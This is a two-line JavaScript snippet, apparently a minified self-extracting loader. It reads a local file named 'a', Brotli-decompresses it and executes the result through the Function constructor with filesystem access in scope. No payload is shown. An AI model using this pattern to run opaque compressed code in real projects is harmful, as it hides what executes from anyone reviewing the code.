import f from "fs";import z from "zlib"
Function("f","with(f){"+z.brotliDecompressSync(f.readFileSync("a"))+"}")(f)
